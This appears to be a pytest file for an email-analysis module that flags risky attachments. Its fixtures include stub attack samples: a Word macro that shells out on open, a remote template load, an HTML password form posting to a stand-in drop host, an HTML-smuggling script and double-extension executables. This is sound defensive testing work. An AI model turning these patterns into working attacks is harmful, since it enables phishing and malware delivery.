from __future__ import annotations

from email.message import EmailMessage

import pytest
from documents import macros, ole, word, zipped

from eviforge.modules.email import EmailModule
from eviforge.sample import mail, price_list


def titles(result: dict) -> dict[str, str]:
    return {item["title"]: item["severity"] for item in result["findings"]}


def letter(subject: str, *, sender: str = "Jo <jo@shop.example>", text: str = "Hello") -> EmailMessage:
    message = EmailMessage()
    message["From"], message["To"], message["Subject"], message["Date"] = sender, "sam@bakery.example", subject, "Sat, 14 Mar 2026 02:11:00 +0000"
    message.set_content(text)
    return message


def test_the_trap_in_the_sample_mail_is_found(look, tmp_path) -> None:
    mail(tmp_path / "overdue.eml")
    result = look(EmailModule, tmp_path / "overdue.eml")
    trap = next(item for item in result["findings"] if item["title"] == "The attachment price list.docx loads something from another computer")
    assert (trap["severity"], trap["where"]) == ("high", "http://files.example.net/letterhead.dotm")
    attached = result["messages"][0]["attachments"][0]
    assert attached["name"] == "price list.docx" and attached["saved_as"].endswith("/001-price_list.docx")
    assert next(tmp_path.rglob("001-price_list.docx")).read_bytes() == price_list()


@pytest.mark.parametrize(("name", "content", "expected"), [
    ("plan.docx", word(), {}),
    ("notes.txt", b"Buy flour", {}),
    ("order.doc", ole(macros({"ThisDocument": 'Sub Document_Open()\nShell "calc.exe"\nEnd Sub\n'}) | {"WordDocument": bytes(600)}), {"The attachment order.doc contains a macro that starts other programs": "high"}),
    ("tools.zip", zipped({"setup.exe": b"MZ"}), {"The attachment tools.zip carries 1 file that can run": "medium"}),
    ("photos.iso", bytes(3000), {"The attachment photos.iso is a disk image": "high"}),
    ("invoice.pdf.exe", b"MZ", {"The attachment invoice.pdf.exe hides what it is": "high"}),
    ("login.html", b'<html><form action="https://drop.example/in"><input name=p type="password"></form>', {"The attachment login.html asks for a password": "high"}),
    ("voice.htm", b'<html><script>open(URL.createObjectURL(new Blob([atob("TVqQ")])))</script>', {"The attachment voice.htm puts a file together in the browser": "high"}),
    ("cut.docx", word()[:300], {}),
])
def test_attachments_are_examined(look, name: str, content: bytes, expected: dict[str, str]) -> None:
    message = letter("Your order")
    message.add_attachment(content, maintype="application", subtype="octet-stream", filename=name)
    result = look(EmailModule, ("order.eml", bytes(message)))
    assert titles(result) == expected
    assert result["messages"][0]["attachments"][0]["size"] == len(content)


def test_a_forwarded_mail_is_read_as_a_mail_of_its_own(look) -> None:
    trap = letter("You won", sender="Prize <win@g00gle.example>", text="Claim it: http://203.0.113.9/prize")
    trap.add_attachment(b"MZ", maintype="application", subtype="octet-stream", filename="prize.scr")
    outer = letter("FW: is this real?")
    outer.add_attachment(trap)
    outer.add_attachment(bytes(trap), maintype="application", subtype="octet-stream", filename="saved.eml")
    result = look(EmailModule, ("forwarded.eml", bytes(outer)))
    assert [(item["subject"], item["attached_to"]) for item in result["messages"]] == [("FW: is this real?", None), ("You won", "FW: is this real?"), ("You won", "FW: is this real?")]
    assert "Claim it" not in result["messages"][0]["text"] and result["messages"][0]["links"] == []
    assert titles(result)["The attachment prize.scr is a program"] == "high"


def test_the_same_attachment_in_many_mails_is_kept_once(look, tmp_path) -> None:
    box = b""
    for day in range(3):
        message = letter(f"News {day}")
        message.add_attachment(b"GIF89a" + bytes(50), maintype="image", subtype="gif")
        box += b"From news@shop.example Sat Mar 14 02:11:00 2026\n" + bytes(message) + b"\n"
    result = look(EmailModule, ("news.mbox", box))
    assert [item["name"] for message in result["messages"] for item in message["attachments"]] == ["attachment.gif"] * 3
    assert [path.name for path in tmp_path.rglob("*.gif")] == ["001-attachment.gif"]
